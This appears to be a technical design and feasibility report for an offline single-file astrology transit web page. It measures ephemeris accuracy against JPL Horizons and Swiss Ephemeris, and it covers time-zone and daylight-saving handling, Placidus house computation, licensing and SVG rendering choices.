- npm `astronomia@4.3.0` (MIT), `sweph@2.10.3-8` ((AGPL-3.0-or-later OR LGPL-3.0-or-later)), `swisseph-wasm@0.1.0` (GPL-3.0-or-later), `tz-lookup@6.1.25` (CC0-1.0) via `npm view` [READ]
- GeoNames export README, https://download.geonames.org/export/dump/readme.txt (CC BY 4.0; per-city IANA `timezone` column) [READ]; Natural Earth terms (public domain), https://www.naturalearthdata.com/about/terms-of-use/ [READ]
- Wikipedia, *Astrological aspect* (revision of 4 Nov 2026), used only to judge it as a source for AC-33 [READ]

### Ephemeris method: options, evidence, and the 0.1° question

**Reference frame decision (answers "apparent or geometric?").** Tolerance AC-22 is 0.1° of tropical ecliptic longitude *of date*. Horizons quantity 31 is "observer-centred IAU76/80 ecliptic-of-date apparent position, with light-time, gravitational deflection and stellar aberration" [READ, Horizons output text]. Using full VSOP87D (no truncation) so that truncation does not mix in, I measured what each correction is worth against that reference [RAN, 404 instants, 1900–2100, TT-labelled]:

| Correction omitted | Max error over all 10 bodies |
|---|---|
| none (light-time + aberration + nutation) | 0.0003° (Moon 0.0027°, Pluto 0.0009°) |
| aberration | 0.0058–0.0066° |
| nutation in longitude | 0.0052–0.0062° |
| aberration and nutation | 0.0106–0.0112° (Moon 0.0062°) |

So **0.1° does not need apparent positions**: geometric mean-equinox positions would already be within ≈0.011–0.02° [RAN; the extra from omitting light-time was not isolated for the planets, only seen indirectly in the Standish prototype where Mercury fell from 0.0215° to 0.0138° when light-time was added]. I still choose **apparent, true equinox of date** (light-time, first-order annual aberration, nutation), because it is what Horizons and Swiss Ephemeris return, so Step 9 compares like with like, and the cost is a few lines or zero when a library does it. The page names the frame as "equinozio vero della data" (A5, AC-21).

**Time scale.** VSOP87 and Meeus series take dynamical time (TT) [READ, VSOP87.doc]; the device clock gives UTC. TT−UT = ΔT ≈ 76 s today [RAN: Espenak–Meeus polynomial 75.60 s at 2026-11-15]. Measured Moon speed 0.000139°/s [RAN], so **0.1° of Moon equals about 720 s of ΔT error** [INFERRED]. The Espenak–Meeus extrapolation to 2100 gives 202.7 s [RAN]; against Horizons the Moon error at 2100-12-31 grows to 0.022° with UT-labelled input, versus 0.0027° when both sides use TT [RAN]. ΔT uncertainty therefore costs ≤0.02° at the end of the range and cannot threaten 0.1°. (My attempt to back out Horizons' own ΔT from the UT/TT reference pair assumed a constant Moon speed and gave unreliable numbers; I do not rely on it.)

**Options table.** "Published" = what the source claims. "Measured" = my run against Horizons, 404 instants, 1900–2100, apparent longitude. Sampling under-estimates maxima (see the dense-sweep line below the table).

| # | Option | Published accuracy and where it comes from | Measured here (max error, 1900–2100) | Code/data size | Covers 1900–2100? |
|---|---|---|---|---|---|
| 1 | JPL Keplerian elements, Table 1 (Standish) | Nominal heliocentric longitude error, 1800–2050: Mercury 15″, Venus 20″, EMB 20″, Mars 40″, Jupiter 400″, Saturn 600″, Uranus 50″, Neptune 10″ [READ, JPL SSD page]. Elements "are not valid outside the given time-interval" [READ]. | **My own prototype**: Jupiter 0.175°, **Saturn 0.338°** (0.225° up to 2050), Uranus 0.058°, Mars 0.043°, Neptune 0.026°, Venus 0.016°, Mercury 0.009° [RAN]. Pluto and Moon not covered by the table (Meeus ch.37 and ch.47 used). | ≈1.5 KB of constants [INFERRED] | **No**: valid to 2050 only |
| 2 | JPL Table 2a/2b (3000 BC–3000 AD) | Heliocentric errors 20″–2000″, e.g. Jupiter 600″, Saturn 1000″, Uranus 2000″, Neptune 400″ [READ, same page] | **My own prototype**: Saturn 0.381°, Jupiter 0.201°, Uranus 0.193°, Neptune 0.098°, Mars 0.092° [RAN] | ≈2 KB [INFERRED] | Yes, but less accurate than Table 1 |
| 3 | Truncated VSOP87D + Meeus ch.47 Moon + Meeus ch.37 Pluto, own code | Full VSOP87 over 1900–2100: Mercury 0.001″, Venus 0.006″, EMB 0.005″, Mars 0.023″, Jupiter 0.020″, Saturn 0.100″, Uranus 0.016″, Neptune 0.030″ (a secondary quotation of Bretagnon & Francou 1988, p. 310; JEphem page, READ). Moon, Meeus simplified ELP: ≈10″ in longitude [READ, astronomia docs]. Pluto ch.37: stated validity 1885–2099 [RECALLED, not verified here]. | **My own prototype**, data from npm `astronomia` (MIT): with a 1e-4 amplitude cut (320 terms for 8 bodies, ≈11.8 KB JSON): Mars 0.035°, Venus 0.024°, Jupiter 0.022°, Saturn 0.016°, Uranus 0.015°, Neptune 0.014°, Mercury 0.013°, Sun 0.008°, Moon 0.0027°, Pluto 0.0009° [RAN]. Cut 3e-5 (500 terms, ≈17.5 KB): worst Mars 0.0285°. Cut 1e-5 (778 terms, ≈27 KB): worst Mars 0.0088°. | ≈12–27 KB planets + Moon file 8.5 KB + Pluto file 7.0 KB + nutation 7.5 KB [RAN file sizes], so ≈35–50 KB | **Yes**. Pluto error stayed 0.001° on 40 extra instants out to 2102.0 [RAN]. |
| 4 | Full VSOP87D + full ELP2000-82 | Arcsecond-level (same VSOP87 table above) | Full VSOP87D: ≤0.0009° (Neptune 0.0008°, Pluto 0.0009° via ch.37) [RAN] | planets 1,554,451 B raw; ELP 655,846 B (reduced) to 4,966,008 B (full) [RAN directory sizes] | Yes, but 40–150× the size for no benefit at 0.1° |
| 5 | **Embed `astronomy-engine` 2.1.19** (MIT, browser min build 116,424 B) | "within ±1 arcminute" (0.0167°) of NOVAS; truncated VSOP87; custom Pluto model checked against NOVAS and TOP2013 [READ, README]. The author tests against Horizons and NOVAS, so my comparison is **not blind**. | `GeoVector(…, aberration=true)` / `GeoMoon` + `Rotation_EQJ_ECT`. **With UT-labelled input, which is what the page will really supply** (`cmp_ae.mjs`, the library's own ΔT): **max 0.0218° (Moon, worst at 2100-12-31; 0.0181° for instants before 2090; I attribute this to the difference between the library's ΔT model and the ΔT Horizons applies, roughly 130–160 s at 0.000139°/s [INFERRED, not isolated])**, Neptune 0.0052°, Mercury 0.0048°, Venus 0.0047°, Saturn 0.0034°, Mars 0.0034°, Uranus 0.0033°, Jupiter 0.0027°, Pluto 0.0024°, Sun 0.0017° [RAN, 404 instants]. With the instant matched in TT (ΔT removed, `ae2.mjs`): max 0.0052° (Neptune), Moon 0.0011° [RAN]. At the real clock instant 2026-11-15T00:32:17Z, 10 bodies vs Horizons: worst 0.0034° (Neptune), Moon 0.0007° [RAN]. Speed 0.18 ms per 10-body evaluation in Node [RAN]. | 116,424 B | **Yes** (README: "millennia before or after") |
| 6 | Swiss Ephemeris compiled to WASM | Arcsecond-level (Moshier mode needs no data files) | `sweph` 2.10.03 Moshier vs Horizons: max 0.00065° (Moon) [RAN] | not measured | Yes, but npm `swisseph-wasm` is GPL-3.0-or-later and `sweph` is (AGPL-3.0-or-later OR LGPL-3.0-or-later) [READ, `npm view`]: embedding would make the whole HTML file GPL/AGPL. **Rejected for shipping.** Used only as a Step 9 reference (not shipped, so no licence issue). |
| 7 | Precomputed Chebyshev tables fitted to Horizons output | n/a | Not built. | Moon needs segments of days over 200 years: hundreds of KB [INFERRED] | Yes. **Rejected**: the data would *come from* the AC-23 reference, destroying its independence. |

**Dense-sweep correction (important).** 404 samples under-state the maximum. For option 3 at the 1e-4 cut, a 20,000-instant sweep against the *full* VSOP87D series (same theory, so this isolates truncation only; it is **not** an independent check) gave Mars 0.054°, Venus 0.033°, Jupiter 0.024°, Mercury 0.020° [RAN], versus 0.035° for Mars in the 404-sample run. That is a margin of only 1.8× at 0.1° for the 1e-4 cut. At 3e-5 the dense worst case is Mars 0.030° (3.4×) and at 1e-5 it is 0.011° (9×) [RAN]. I did not run the dense sweep for option 5; its only dense evidence is the author's ±1′ claim [READ] plus the 404-sample maximum of 0.0052° [RAN]. Both put option 5 at least 4.5× inside 0.1° (worst measured: 0.0218° for the Moon at 2100 with UT input).

**Independence of the references (answers AC-23).** Swiss Ephemeris (Moshier) and Horizons agree to 0.00065° on all 404 instants [RAN], i.e. two independent references agree about 150× tighter than the 0.1° tolerance, so the choice between them does not matter for AC-22. My own prototypes (options 1, 2, 3, and my Placidus code) were compared to an external reference, but they are **my code**: they are feasibility evidence and are **not** AC-23 verification of the deliverable. The comparison of option 5 against Horizons is externally referenced but, as noted, the library was tuned and tested against that same Horizons, so Step 9 should also (a) use Swiss Ephemeris as a second reference and (b) pick instants that are not obviously in the library's own test suite. One more point on the value of an independent reference: my first Sun result in the VSOP prototype was 0.0058° instead of 0.00006° because I had applied a light-time iteration to the Sun twice; the Horizons comparison exposed it and I fixed it. The same class of integration bug is what AC-22 exists to catch.

### Feasibility findings

**Verdict on 0.1° (A9): feasible for all 10 bodies over 1900-01-01…2100-12-31, and not disproportionate. I propose no change to the tolerance.** Evidence: options 3 (own code, with a 3e-5 cut or finer) and 5 (embedded library) are measured at 0.0218° (option 5, 404 instants, UT input, Moon at the 2100 edge; 0.0052° for the planets) and 0.030° (option 3 at the 3e-5 cut, dense sweep) against an independent reference. The JPL approximate-element tables (options 1 and 2) **cannot** meet 0.1° for Jupiter and Saturn, and Table 1 is not valid after 2050 by JPL's own statement [READ]; the JPL page's own published nominal errors for Jupiter (400″ = 0.111°) and Saturn (600″ = 0.167°) in the best interval already reach or exceed 0.1° before geocentric amplification [INFERRED], so that conclusion does not depend on my prototype being bug-free. **Standish elements are rejected for this reason, not because of effort.**

No AC is infeasible and no two ACs contradict each other. The following items need clarification or an amendment; I list them by ID so that nothing is silently weakened. None changes a Must-have threshold; items marked **→ Step 2** add or refine an AC and therefore have to go back to the Product Owner.

1. **AC-23 (verification set).** (a) It mixes time scales ("1900-01-01 00:00 UT" and "2000-01-01 12:00 TT"). The page takes UTC, so the J2000.0 instant is 11:58:55.8 UT (ΔT ≈ 64.2 s [RECALLED: 32.184 s + 32 leap seconds; my Espenak–Meeus run gave 63.85 s]); Step 9 must record the time scale used in each reference query. The effect is only 0.009° for the Moon, so this is hygiene, not feasibility. (b) Independence: see above. **→ Step 2 (clarification only).**
2. **AC-25 and AC-26 (Asc, MC, houses).** Feasible: my own Asc/MC/Placidus formulae, fed with `astronomy-engine` sidereal time and obliquity, differ from Swiss Ephemeris 2.10.03 `houses()` by at most 0.0052° (64.1°N), 0.0024° at 60°S, 0.0023–0.0024° at 60°N, and 0.0006–0.0014° at lower latitudes, 400 random (instant, longitude) pairs per latitude, 1900–2100 [RAN]. The *Ascendant is very time-sensitive*: it moves up to 0.446°/min at 41.9°N, 0.63°/min at 52.5°N, 1.09°/min at 60°N and 10.4°/min at 66°N [RAN, own formula]. So 0.1° of Ascendant corresponds to about 13 s of clock time at 42°N and about 0.6 s at 66°N. Two consequences: (i) the tolerance measures *computation* given an exact instant, not how well the true Ascendant is known, because the user enters minutes (half a minute of input resolution is ±0.2° at 42°N); (ii) in Step 9, reference and page must use exactly the same instant and the same convention for UT1/UTC (the 0.9 s difference is ≈0.004° of sidereal time, [INFERRED]).
3. **AC-15 (house system undefined).** Placidus is undefined at |φ| ≥ 90° − ε ≈ 66.56°. My iteration and Swiss Ephemeris both returned valid cusps at 66.5° and both flagged failure at 66.6°, 67°, 70° and 89° (and at −67°) [RAN, `polar.mjs`]. **No city in the bundled list will trigger this** (the northernmost national capital is Reykjavík, 64.1°N [RECALLED]), so only the manual path (AC-10) can reach it, and the Step 9 fixture for AC-15 must use the manual path (e.g. 69.65°N, 18.96°E). Gap found: for latitudes above 66.56° my naive Ascendant/MC formula differs from Swiss Ephemeris' returned points by ≈180° [RAN]. This is a convention issue: Swiss returns the *eastern-horizon* intersection, whereas an `atan2` formula can return the western one. The Builder must implement an explicit "east of the meridian" rule, and Step 9 must verify one polar case against Swiss before Asc/MC are shown there; if it cannot be verified, Asc and MC are hidden for |φ| ≥ 66.5° exactly as for an unknown birth time (AC-48 then puts 0° Ariete at the left). This keeps AC-15 ("does not draw invented houses; planets and aspects still shown") intact. A bug in my script's "disagree" column was found and that column is discarded; the `mineUndefined`/`swissFlagged` columns and the `polar.mjs` printout are the evidence used.
4. **AC-16 (plausibility threshold, Architect's decision).** I computed |UTC offset − longitude/15| (wrapped to ±12 h) for 14 real or deliberately wrong place/zone combinations [RAN, `plaus.mjs`]. Legitimate extremes: Western China at 73.5°E under Beijing time +8: 3.10 h; Nome AK in summer 3.03 h; Kashgar 2.93 h; A Coruña in summer 2.56 h; Rome in summer 1.17 h. Gross input errors: Rome's zone at New York's longitude 5.93 h; New York's zone at Rome's longitude 5.83 h. **Proposed threshold: warn if the difference exceeds 3.5 h.** It leaves 0.4 h above the largest legitimate case I found and 2.3 h below the gross errors. Limits, stated honestly: my sample has 14 points, so a legitimate case above 3.5 h may exist (a false warning is harmless because it is non-blocking); and the check **cannot** detect a one-hour slip: Paris's zone at Rome's longitude gives only 0.17 h of difference [RAN] and is in practice the same offset as Rome, while a wrong DST decision (one hour) stays far below 3.5 h. One hour of clock time is 15° of ARMC, and at 41.9°N the Ascendant moved 0.77–1.78° per degree of ARMC [INFERRED from the measured 0.193–0.446°/min against 0.25° of ARMC per minute], so a one-hour input error shifts the Ascendant by roughly 12–27° and the Moon by about 0.55°. The real defence against subtle errors is AC-11 (the "dati interpretati" block), not AC-16.
5. **AC-17 (unknown birth time).** The Moon's half-day uncertainty is up to ±7.6° [RAN, sampled maximum over 400 instants; Step 2's "about ±6.5°" is the mean-speed figure], so excluding the natal Moon is justified. The same sampling gives max ±1.10° for Mercury, ±0.63° Venus, ±0.51° Sun, ±0.40° Mars, ±0.12° Jupiter, ±0.065° Saturn, and ≤0.03° for Uranus, Neptune and Pluto [RAN]. Mercury's ±1.1° is more than half of its 2° orb, so excluding only the Moon still leaves transits whose active/inactive status is uncertain. **Proposal → Step 2 (Should-have refinement):** when the time is unknown, compute natal positions for local noon (minimising the worst-case error to ±12 h), exclude the Moon as specified, and show next to each natal body its uncertainty, with a visible note. This is a refinement of an unmet case, not a weakening.
6. **AC-33 (source of the keyword table).** No candidate source has been fetched and verified for licence; see "Descriptions" below. **→ operator may veto** (as Step 2 already says).
7. **AC-58 (glyphs): a trap, not an infeasibility.** In headless Edge 157 and Chrome 157 on Windows, the plain code points U+2648–U+2653 render as **coloured emoji** [RAN, screenshots of both browsers: row "A plain"]. This would fail AC-58 outright. Appending the text-presentation selector U+FE0E renders them as monochrome text glyphs in both browsers (row B); the body glyphs U+2609, U+263D, U+263F, U+2640, U+2642–U+2647 render as text glyphs with or without U+FE0E (rows C and D); an explicit `font-family: "Segoe UI Symbol"` also works (row E). I tested these in an HTML `<div>` only, **not inside SVG `<text>`**, and not in Firefox, Safari or any non-Windows OS. Step 9 must re-check in the SVG.
8. **AC-14 (gap/ambiguous local time).** Feasible and tested (see Time zone). Architect's reading of "not resolved silently" is given there. **→ Step 2 (clarification):** Step 2 should confirm that *rejecting* a non-existent local time (instead of picking an interpretation and warning) is acceptable. It is stricter than AC-14's wording and removes a state the user cannot meaningfully mean.
9. **New finding, not in Step 2 → Step 2 (add, Should-have): births before 1970.** The offset for a birth place comes from the browser's own IANA database. My recollection is that the tz project treats data before 1970 as best-effort and merges some zones' pre-1970 histories into a canonical zone [RECALLED, not verified today; mark for verification]. I confirmed only that Edge, Chrome, Node and Python all give the same answers on 17 cases, which shows the browsers agree with each other and with the same IANA data, not that the data is historically right. I propose a visible non-blocking note when the birth date is before 1970-01-01: "offset storico dedotto dal database dei fusi orari del browser: verificare".

**Pointers that are not AC changes:** the 60 s refresh in AC-35 is easily met (an evaluation of all ten bodies took 0.18 ms with the library, 0.87 ms with my own prototype in Node [RAN]); and the AC-22 verification set has only 5 instants, but a script comparing 404 or more instants takes seconds, so I recommend Step 9 use at least 50, which is a Scientist choice and not an AC change.

### Time zone and daylight saving without a server (AC-09, AC-10, AC-11, AC-12, AC-13, AC-14, AC-16)

**Mechanism.** `Intl.DateTimeFormat` with an IANA `timeZone` and `formatToParts` yields wall-clock fields for any UTC instant; the offset is `wallclock-as-UTC − instant`. To resolve a *local* birth time, probe the offsets in force at nearby instants (±36 h), keep the candidates `t = local − offset` whose own offset equals the one assumed, and classify: **zero candidates = non-existent (spring-forward gap), one = unique, two = ambiguous (autumn overlap)**. No library and no data file is needed; the data is the browser's own ICU/tzdata.

**What I ran [RAN].** My resolver on 17 cases in Node 26 (ICU 78.3, tzdata 2026e), in headless Edge 157 and Chrome 157 (identical output), and the same 15 offset cases in Python `zoneinfo` (tzdata 2026b, fold 0/1): Europe/Rome 2024-03-31 02:30 → gap; 2024-10-27 02:30 → ambiguous (+2 h / +1 h); Europe/Rome 1900 → +1 h; 1944, 1946, 1966, 1975 → +2 h (as returned by the database, correct or not); America/New_York 1918-03-31 02:30 → gap; Asia/Kolkata 1942 → +6.5 h; Europe/Moscow 2011 → +4 h and 2015 → +3 h; Europe/Dublin 1971 → +1 h; Africa/Casablanca 2020-04-30 → +0 h; Asia/Tehran 2022-09 → +4.5 h; Europe/Rome 2060 and 2100 → +2 h. Python agreed on every non-gap offset and flagged the same gap/overlap through `fold`. Browsers expose 418 zone names via `Intl.supportedValuesOf('timeZone')`, which does not list `UTC` or the retired alias `Europe/Kiev`, though the latter is still accepted by the constructor [RAN, Edge and Chrome].

**Limits (do not oversell).**
1. *Agreement is not truth.* All four runtimes consume IANA data, so agreement shows the implementations are consistent, not that every historical offset is correct. Pre-1970 data is the weakest part of IANA, and for some zones pre-1970 history is merged into another zone [RECALLED, not verified today; flagged above as new item 9]. For Rome 1944 the database returned +2 h; I did not check what historians would say for the occupied/liberated regions, and this is exactly the case where one zone name cannot be right for the whole country.
2. *Future rules.* 2060 and 2100 return the current DST rule (+2 h in summer). That is an extrapolation, not knowledge; no ACs use future births but A10 allows them. The UI must label births after today as "regola futura ipotizzata" (non-blocking).
3. *Browser database versions differ* between users and between Chrome and Firefox. I know the tzdata version only for Node (2026e) and Python (2026b) [RAN]; I did not read the tzdata version inside Edge or Chrome, and Firefox was not tested. Therefore AC-11 must print the offset used, and the Step 9 fixtures must be limited to cases whose answer is identical in tzdata 2024a+ and later (current Italian rules since 1980 qualify).
4. `Intl.supportedValuesOf` does not enumerate links; the manual path (AC-10) must offer a searchable list of the 418 names and may also accept aliases that the constructor accepts.

**AC-14 design.** Gap → **reject with a visible message** next to the time field ("l'ora locale non esiste: alle 02:00 le lancette sono state portate alle 03:00") and offer the two adjacent valid times as one-click choices. Ambiguity → accept, **use the first occurrence (the earlier instant, the DST offset), show a warning naming both interpretations and their UTC offsets**, and offer a one-click switch to the second. AC-11's block always states which one was used. No state is silent. (Gap rejection is stricter than the AC's wording; flagged as item 8.)

**Place list (AC-09, AC-10).**
- *One selection supplies lat, lon and IANA zone together* (UX Coherence P1). Data: a JSON-style array of `[name, province/country code, lat, lon, tz]`.
- *Source:* GeoNames (CC BY 4.0 [READ]; attribution must appear on the page) has an explicit `timezone` column and `latitude`/`longitude` per record [READ, README]. Candidate subset: the 107 Italian provincial capitals (the exact count to be confirmed from ISTAT or GeoNames; I did not verify the number today) plus 195-odd national capitals [RECALLED, count unverified]. Estimated ≈300 rows × ≈45 B ≈ 13 KB. I did **not** download the GeoNames extract today, so the row contents are a plan, not a measurement. Because Step 2 said "at least", the Builder may add all Italian *comuni* ≥ 15,000 inhabitants (GeoNames `cities15000`, ≈25,000 rows worldwide [READ]) only if size stays reasonable; I recommend against it: a user born in a small comune will use the manual path or the nearest listed city, which is a ≤0.5° longitude error (≈2 min of birth-time effect on the Ascendant ≈ 0.9° — worth stating on the page).
- *Manual path (AC-10):* decimal lat/lon + searchable IANA zone; **the zone is not auto-derived from coordinates**, because a point-in-polygon lookup needs ≈73 KB (`tz-lookup@6.1.25`, CC0 [READ]; its `tz.js` is 73,439 B [RAN]). I tested it on 12 points [RAN]: it returned `Africa/Tunis` for Lampedusa (an Italian island that uses Rome's civil time, so this is wrong for the purpose) and `Asia/Urumqi` for Kashgar (a geographically defensible tz-database zone, but the official clock there is Beijing time, so the *historical offset* the user needs may differ). The other 10 looked right to me, but I did not check each against an authority. Wrong in precisely the sensitive borderline cases and bundled for a rarely used path: **not adopted now**, kept as a possible later improvement. Instead AC-16 catches gross mismatches.
- *Offline guarantee:* no geocoding; the list is data in the file.
- *The list is also a test oracle:* every row's tz must be a name `Intl` accepts (Step 9 can verify all rows in a loop).

### House system, Ascendant and Midheaven (A11, AC-15, AC-25, AC-26, AC-48)
- **Placidus is feasible** at roughly 40 lines (iterate the semi-arc equation for cusps 11, 12, 2, 3 from MC/Asc; 10, 1, 4, 7 are direct). My implementation matched Swiss Ephemeris within 0.0052° at 64.1°N and within 0.0006–0.0024° elsewhere [RAN], with full nutation or the 4-term formula producing the same figures to 0.0001° at most [RAN, `proto_houses.mjs` printed both].
- **Reference for Step 9:** Swiss Ephemeris `swe_houses` with flag `'P'` (npm `sweph`, installed here and callable) plus one published worked example. Because my code and Swiss implement the same textbook definitions, a shared *convention* error (e.g. house numbering direction) would not show up; Step 9 should also compare the Ascendant and MC with Horizons-free sources: Meeus ch.14 worked example [RECALLED, not verified], or an astrologer-grade site (a human check).
- **Placidus undefined at |φ| ≥ 90° − ε ≈ 66.56°.** Behaviour specified above (finding 3). The design obligation: the code returns `{status:'undefined', reason}` rather than NaN, and the UI shows the AC-15 message while all planets, aspects and the table are unaffected. If Placidus fails inside the iteration at lower latitudes (it did not in my tests: none of 300 samples at any latitude ≤66° failed) the same path is used.
- **Fallback if the operator rejects Placidus:** Whole Sign is trivial (the cusp is 0° of the sign of the Ascendant) and defined everywhere except where the Ascendant itself is ill-defined. The component boundary below isolates the choice in one function (`computeHouses`), so switching costs hours, not days.

### Single-file architecture

**One HTML file, three inline blocks, one global namespace `Astr`:**
1. `<style>`: layout, wheel styling, print-free, high-contrast palette (AC-60), `font-variant-emoji: text` plus an explicit symbol font stack.
2. `<script id="vendor">`: the unmodified `astronomy.browser.min.js` (116,424 B, SHA-256 `F41139A87941EA017AB902B954C9389FA27EA72083D7FAB4971756D7769D14E6` as installed from npm today [RAN]), preceded by its MIT notice, giving the global `Astronomy`. **Tested [RAN]:** the library embedded inline in a 117,494 B HTML file under `file://` in Edge 157 and Chrome 157 exposes `Astronomy`, runs `GeoVector`/`SphereFromVector`/`Rotation_EQJ_ECT`, and computed Jupiter at J2000.0 as 25.2541998° (the page used UT 12:00 and Horizons' value at that instant, 25.2530685°, differs by 0.0011°, consistent with the 0.0027° measured in Node for Jupiter; I attribute the residue to ΔT/time-scale and library truncation but did not separate them [INFERRED]). It contains neither `</script>` nor `<!--` [RAN], so inlining is safe.
3. `<script id="app">` in layers, each depending only on the layers above it (a directed acyclic dependency graph, no cycles):

```
L0  data      : TABLES (signs, bodies, aspects, orbs, keyword table, place list)   — pure constants
L1  astro     : eclipticLongitude(body, instant), isRetrograde, ascMc(jd, lat, lon), housesPlacidus  — pure, no DOM
L2  timeres   : resolveLocalTime(tz, y,m,d,h,mi) → {ok|gap|ambiguous, candidates}; offsetAt()      — pure, uses Intl
L3  engine    : computeNatal(birth) → NatalChart ; computeSnapshot(natal, instant) → Snapshot       — pure, deterministic
L4  describe  : describeTransit(transit) → Italian text from L0 keyword table                     — pure
L5  view      : renderWheel(snapshot), renderTable(snapshot), renderStatus(...)                    — DOM only, takes ONE snapshot
L6  app/state : form handling, validation, localStorage, timer, visibility, error banner, selection, verification hook
```
L0–L4 contain no DOM access and no clock access, so they run unchanged in Node for tests (Step 7 self-test). Only L6 reads `Date.now()`.

**Data flow that guarantees AC-54 and AC-55.** One function `computeSnapshot(natal, instantMs)` returns an immutable object:
```
Snapshot = { instantUtcMs, instantLocalString, ttJd, transiting:[{body, lon, retro}],
             natalPoints:[{key, lon}], transits:[Transit], houses|null, status }
Transit  = { id:"T:<transitingBody>:<aspect>:<natalPoint>", body, aspect, natal, orb, applying, desc }
```
`renderWheel` and `renderTable` both iterate **only `snapshot.transits`**, never recompute, so their sets cannot differ; the timestamp shown in both is `snapshot.instantUtcMs`. L6 swaps the DOM in one synchronous step per tick (render table + SVG into a detached fragment, then replace), so no frame shows a half-updated pair.

**Machine-identifiable transits (AC-54).** Every displayed transit carries `data-transit-id="T:Saturno:quadrato:Sole"` (ids built from fixed internal keys, not display text) on the SVG line group *and* on the table row, plus `data-orb` and `data-desc-id`. A script finds `document.querySelectorAll('[data-transit-id]')` per container (`#wheel` and `#table`) and compares the id sets, orbs and description text. A non-visual duplicate is not needed. "No active transit" is rendered with `data-empty="true"` in both containers (AC-41).

**Verification mechanism for an instant (AC-37), not a user feature.** Two options considered:
- (a) A URL hash `#asof=2026-11-15T09:36:00Z`: simple, scriptable, works with `file://`, but a visible user-reachable path (anyone can type it). It is acceptable if, while active, the page shows a persistent red banner "ISTANTE DI VERIFICA — non è l'ora attuale" and stops the clock timer (AC-37 requirement).
- (b) A global function `Astr.verify(instantMs, birthObject)` returning a snapshot and also rendering it, reachable only from the console or a test harness. No UI, no URL.
**Chosen: (b) plus (a) as a thin wrapper**, the hash being parsed once at load. Both route through the same `computeSnapshot`; both set `state.mode="verification"` which pins the banner. Rationale: Step 9 can drive it from Edge/Chrome with an automation harness or from the console, and nothing on the page invites a user to enter dates (the "timeline" remains out of scope). The inert harness-free alternative (changing the system clock) is rejected: it changes the OS for the user's other applications.
**Test harness fact [RAN]:** under `file://` a parent page **cannot** read an iframe's DOM by default (TypeError), only with the browser flag `--allow-file-access-from-files`; and `fetch` of other `file://` pages also fails. Also, localStorage is **shared** across different `file://` pages in the same profile in Edge and Chrome (a value written by `siteA/a.html` was read by `siteB/b.html`). Consequences: (1) Step 9 should drive the page via a browser-automation tool (Playwright or the DevTools protocol), or load the page and call `Astr.verify` through it; DevTools remote debugging is **disabled by policy on this machine** [RAN: "DevTools remote debugging is disallowed by the system admin"], so automation here is limited to `--dump-dom` style runs and to Node tests of L0–L4. That limit must be recorded in the validation matrix. (2) The localStorage key must be namespaced and versioned (`astr.v1.natal`) because other `file://` pages on the same machine, including the existing `epicycles*.html`, share the origin.

**Real-time refresh and visibility (AC-35, AC-38, AC-40).** A single `setTimeout` chain re-armed after each tick (not `setInterval`, so a slow tick cannot stack), period 30 s (half the 60 s limit: leaves a margin when a throttled background tab fires late). On `document.visibilitychange` → `visible`, and on `focus`, run a tick immediately (AC-38 requires ≤ 2 s). Each tick: read `Date.now()`; wrap `computeSnapshot` in try/catch; on success replace DOM and update "ultimo aggiornamento"; on failure show the red banner, keep the old DOM but mark it with a "DATI NON AGGIORNATI dalle HH:MM:SS" overlay (AC-40, Art. 17), and keep retrying. A clock sanity check: if `Date.now()` is `NaN`, earlier than 2020-01-01, or later than 2100-12-31, show the banner and do not render (the page's range is 1900–2100). A watchdog: if no successful tick has happened for 120 s while the tab is visible, the stale overlay appears even if the timer itself died. The "now" check is cheap: 0.18–0.87 ms per snapshot [RAN].
Selection preservation (AC-39): the selected id is stored in state; after re-render the same id is re-selected if it is still in `snapshot.transits`, else cleared with a visible message "il transito selezionato non è più attivo". The table container's scroll position is read and restored; the form fields live outside the re-rendered region. To avoid flicker (AC-61), only rows whose serialised content changed are patched (keyed by transit id).

**Rendering technology: SVG, not canvas.** Reasons: (i) AC-50/51/53/59 need per-element hit targets, hover/click events, highlighting and de-emphasis: native in SVG (`<g data-transit-id>`, CSS classes), laborious in canvas (manual hit-testing); (ii) AC-49 ("measurable on the rendered output") is satisfied by reading SVG attributes and `getBBox`/transforms, which a script can check, while canvas pixels would need OCR/pixel analysis; (iii) AC-54 identifiability comes free from DOM attributes; (iv) resolution independence at 1280×720 and 360×640 via `viewBox` (AC-56/57); (v) text glyphs are real `<text>` (accessible name, selectable, copyable for support). Cost: ~12 natal + 10 transit markers + ≤100 lines is tiny, so no performance risk [INFERRED, not benchmarked]. Canvas rejected.

**Glyphs (AC-58).** `<text>` with the code point + `U+FE0E` and `font-family: "Segoe UI Symbol","Noto Sans Symbols","DejaVu Sans",sans-serif`, plus `font-variant-emoji: text`. Tested only in HTML, not SVG, and not Firefox [RAN, see finding 7]. Fallback that removes the dependency on fonts altogether: draw the 12 sign and 10 body glyphs as short SVG `<path>` symbols in the file (Builder effort: moderate; zero font risk). I recommend the font approach first with an explicit Step 9 SVG check, and the path fallback only if Step 9 fails it. Every glyph carries `<title>` with the Italian name; the table always shows the text name (AC-58, last sentence).

**Glyph collision avoidance (AC-59).** Draw each marker at its true longitude as a short tick on the ring, then place the glyph in a separate radial band, with an iterative angular de-overlap: sort by longitude, repeatedly push neighbours apart to a minimum angular gap (≈ glyph width / ring radius) and relax towards the true longitude, drawing a leader line from tick to displaced glyph. Natal and transit rings are separate, so clustering is per ring. The Builder gets a fixture of ≥4 bodies within 8° and a check that all pairwise glyph bounding boxes (`getBBox`) are disjoint and that each leader ends at the true longitude (AC-49). Not prototyped; labelled Medium confidence.

**Persistence (AC-18).** One key `astr.v1.natal` with `{date, time|null, placeId|manual{lat,lon,tz}, chosenInterpretation}` as JSON. Only the inputs are stored, **never** derived values (offset, UTC), so a change of the browser's tzdata or of a bug fix is applied on the next load (UX Coherence P1). An "Cancella dati" button calls `removeItem`. `localStorage` can throw (disabled, private mode, quota): wrap in try/catch and show "memoria del browser non disponibile: i dati non verranno ricordati" (Art. 17). Verified [RAN]: write in one headless run and read in the next run in both browsers.

